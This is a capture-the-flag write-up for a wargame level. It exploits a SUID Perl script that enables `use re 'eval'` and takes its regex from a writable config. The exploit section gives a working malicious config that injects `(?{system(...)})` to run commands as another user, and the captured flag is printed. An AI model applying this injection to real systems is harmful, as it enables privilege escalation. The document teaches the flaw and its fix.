# level06 — Perl regex code execution (`use re 'eval'`)

## Flag
wizelohxamaiuiia2uinaes4a

## TL;DR
A SUID binary runs a Perl script (`raven.pl`) as flag06. The script has
`use re 'eval';` and matches each log line against a regex **taken from a config
file we can write**. With `use re 'eval'` active, a `(?{ ... })` block inside a
pattern runs arbitrary Perl during matching — so we put code in the config.

## Recon — find the SUID wrapper and the writable config
```sh
id                                        # we are in group raven
ls -la /opt/snowcrash/level06/            # raven is -r-sr-x--- flag06 raven (SUID flag06)
cat /opt/snowcrash/level06/raven.pl       # read the script
ls -la /etc/raven/                        # raven.conf writable by group raven
```
What `raven.pl` does (key lines):
- `use re 'eval';` (line 15) — enables code blocks in **variable** regexes.
- `load_config` (lines 99–103) reads `/etc/raven/raven.conf` and overrides
  `%CONFIG` for existing keys, including `loglevel_pattern` and `log_dir`.
- per log line it runs `$line =~ /$pattern/` (line 282), with
  `$pattern = $CONFIG{loglevel_pattern}`.

Decoy to call out: the header comment mentions `/var/run/raven.conf`, but the code
only ever reads **`/etc/raven/raven.conf`**.

## The vulnerability
By default Perl refuses `(?{...})` code blocks in a regex built from a variable
(exactly to prevent injection). `use re 'eval';` re-enables it. Since `$pattern`
comes from our config and is interpolated into `/$pattern/`, a `(?{...})` block in
it executes arbitrary Perl **as flag06** during the match.

## Exploit
We need at least one log line to match against (no eligible file → early exit;
empty file → the per-line loop never runs the match):
```sh
# 1. a log dir with one line, pointed to via the config's log_dir
mkdir -p /tmp/ravenlogs
echo "INFO: hello" > /tmp/ravenlogs/app.log

# 2. malicious config (also saved as raven.conf in this folder):
#    hijack log_dir, and smuggle Perl into loglevel_pattern
cat > /etc/raven/raven.conf << 'EOF'
log_dir=/tmp/ravenlogs
loglevel_pattern=(?{system("cat /home/flag06/.flag > /tmp/flag06.txt; chmod 666 /tmp/flag06.txt")})
EOF

# 3. trigger: the SUID binary runs raven.pl as flag06
/opt/snowcrash/level06/raven

# 4. read the flag
cat /tmp/flag06.txt
# -> wizelohxamaiuiia2uinaes4a
```
```sh
ssh level07@localhost -p 4242
```

## Why it works
`raven` is SUID flag06, so `raven.pl` runs as flag06. It reads our config,
sets `$pattern` to our `(?{ system(...) })`, and evaluates `$line =~ /$pattern/`.
With `use re 'eval'` active, the `(?{...})` block executes during the match,
running `system(...)` as flag06 — which reads the flag and drops it world-readable.

## Likely defense questions
- **Why do we need a log line at all?** The code block only fires when the regex
  is actually *applied* to a string. No log file → the script exits before
  matching; empty file → the loop body never runs. One non-empty line is enough.
- **Why `log_dir` in the config too?** So the script reads **our** directory (one
  controlled line), guaranteeing the match runs on input we provide.
- **Isn't `(?{...})` normally blocked?** Yes — Perl blocks code blocks in
  interpolated/variable patterns by default. This script re-enabled them with
  `use re 'eval';`, which is the bug.
- **Which file is actually read?** `/etc/raven/raven.conf`. The `/var/run/...`
  path in the comment is a decoy; the code never opens it.

## Security lesson & fix
Never build a regex from untrusted input while `use re 'eval'` is active — a
`(?{...})` block then runs arbitrary code during matching. Remove `use re 'eval'`,
treat config values as data (never interpolate them into a pattern), and don't run
the interpreter SUID over attacker-writable configuration.
